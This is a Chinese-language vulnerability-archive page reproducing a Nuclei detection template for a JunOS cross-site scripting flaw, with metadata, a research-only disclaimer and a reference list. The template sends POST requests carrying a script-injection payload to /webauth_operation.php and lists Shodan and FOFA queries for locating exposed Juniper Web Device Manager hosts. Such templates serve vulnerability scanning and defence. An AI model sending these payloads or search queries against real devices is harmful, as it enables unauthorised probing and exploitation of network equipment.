---
title: 'junos-xss: JunOS - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: juniper
product: junos-xss
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/juniper/junos-xss.yaml
biupoc_url: https://poc.biu.life/ti/UcC_TcDaMJpe5q5ak4f8hKc2FPYWkBPa5UC8z9ZHO40w6O36B8T03TyWnmSYFb-H8l-0KzNeyb1xpQukYq73
references:
- https://supportportal.juniper.net/s/article/2021-10-Security-Bulletin-Junos-OS-Stored-Cross-Site-Scripting-XSS-vulnerability-in-captive-portal-CVE-2021-31355
- https://zeropath.com/blog/cve-2025-59978-juniper-junos-space-xss
- https://www.rapid7.com/db/vulnerabilities/juniper-junos-os-jsa11166/
- https://ccb.belgium.be/advisories/warning-critical-stored-xss-vulnerability-juniper-networks-junos-space-patch-immediately
- https://www.sentinelone.com/vulnerability-database/cve-2021-0268/
- https://scanrepeat.com/vulnerability-database/junos-cross-site-scripting
- https://github.com/advisories/GHSA-qq74-54g4-qw47
- https://securityaffairs.com/183229/security/juniper-patched-nine-critical-flaws-in-junos-space.html
- https://www.tenable.com/plugins/nessus/160087
- https://nvd.nist.gov/vuln/detail/cve-2015-3005
- https://supportportal.juniper.net/s/article/2020-10-Security-Bulletin-Junos-OS-Reflected-Cross-site-Scripting-vulnerability-in-J-Web-and-web-based-HTTP-HTTPS-services-CVE-2020-1673
- https://s4e.io/tools/junos-cross-site-scripting-xss-vulnerability-scanner
- https://attackerkb.com/topics/2SH3aS57fe/junos-os-cross-site-scripting-xss-in-j-web
---

# junos-xss: JunOS - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UcC_TcDaMJpe5q5ak4f8hKc2FPYWkBPa5UC8z9ZHO40w6O36B8T03TyWnmSYFb-H8l-0KzNeyb1xpQukYq73) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：junos-xss
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: junos-xss

info:
  name: JunOS - Cross-Site Scripting
  author: DhiyaneshDK
  severity: medium
  reference:
    - https://labs.watchtowr.com/the-second-wednesday-of-the-first-month-of-every-quarter-juniper-0day-revisited/
  classification:
    cpe: cpe:2.3:o:juniper:junos:*:*:*:*:*:*:*:*
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 2
    vendor: juniper
    product: junos
    shodan-query: title:"Juniper Web Device Manager"
    fofa-query: title="Juniper Web Device Manager"
  tags: junos,xss,vuln
variables:
  string: "{{to_lower(rand_base(2))}}"

http:
  - raw:
      - |
        POST /webauth_operation.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        rs=emit_debug_note&rsargs[]={{string}}&rsargs[]=<script>alert('document.domain');</script>
      - |
        POST /webauth_operation.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        rs=sajax_show_one_stub&rsargs[]={{string}}<script>alert('document.domain');</script>

    stop-at-first-match: true

    matchers-condition: or
    matchers:
      - type: word
        name: emit-debug-note-xss
        words:
          - "ERROR: <script>alert('document.domain');</script>"
          - "monospace"
        condition: and

      - type: word
        name: sajax-show-one-stub-xss
        words:
          - "<script>alert('document.domain');</script>"
          - "wrapper for"
        condition: and
# digest: 4a0a00473045022062810fe4d7eea6ff01cdf85fe95ae10ed5eeb1a01417c6b817184ea83a09cb3c0221008fcd21d3e4328f7d73ef592e099018ec3b8a2693fae4a5c74862d10087b3e499:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_junos-xss-junos-cross-site-scripting.yaml`](../../pocs/2025/2025_junos-xss-junos-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/juniper/junos-xss.yaml
- https://supportportal.juniper.net/s/article/2021-10-Security-Bulletin-Junos-OS-Stored-Cross-Site-Scripting-XSS-vulnerability-in-captive-portal-CVE-2021-31355
- https://zeropath.com/blog/cve-2025-59978-juniper-junos-space-xss
- https://www.rapid7.com/db/vulnerabilities/juniper-junos-os-jsa11166/
- https://ccb.belgium.be/advisories/warning-critical-stored-xss-vulnerability-juniper-networks-junos-space-patch-immediately
- https://www.sentinelone.com/vulnerability-database/cve-2021-0268/
- https://scanrepeat.com/vulnerability-database/junos-cross-site-scripting
- https://github.com/advisories/GHSA-qq74-54g4-qw47
- https://securityaffairs.com/183229/security/juniper-patched-nine-critical-flaws-in-junos-space.html
- https://www.tenable.com/plugins/nessus/160087
- https://nvd.nist.gov/vuln/detail/cve-2015-3005
- https://supportportal.juniper.net/s/article/2020-10-Security-Bulletin-Junos-OS-Reflected-Cross-site-Scripting-vulnerability-in-J-Web-and-web-based-HTTP-HTTPS-services-CVE-2020-1673
- https://s4e.io/tools/junos-cross-site-scripting-xss-vulnerability-scanner
- https://attackerkb.com/topics/2SH3aS57fe/junos-os-cross-site-scripting-xss-in-j-web
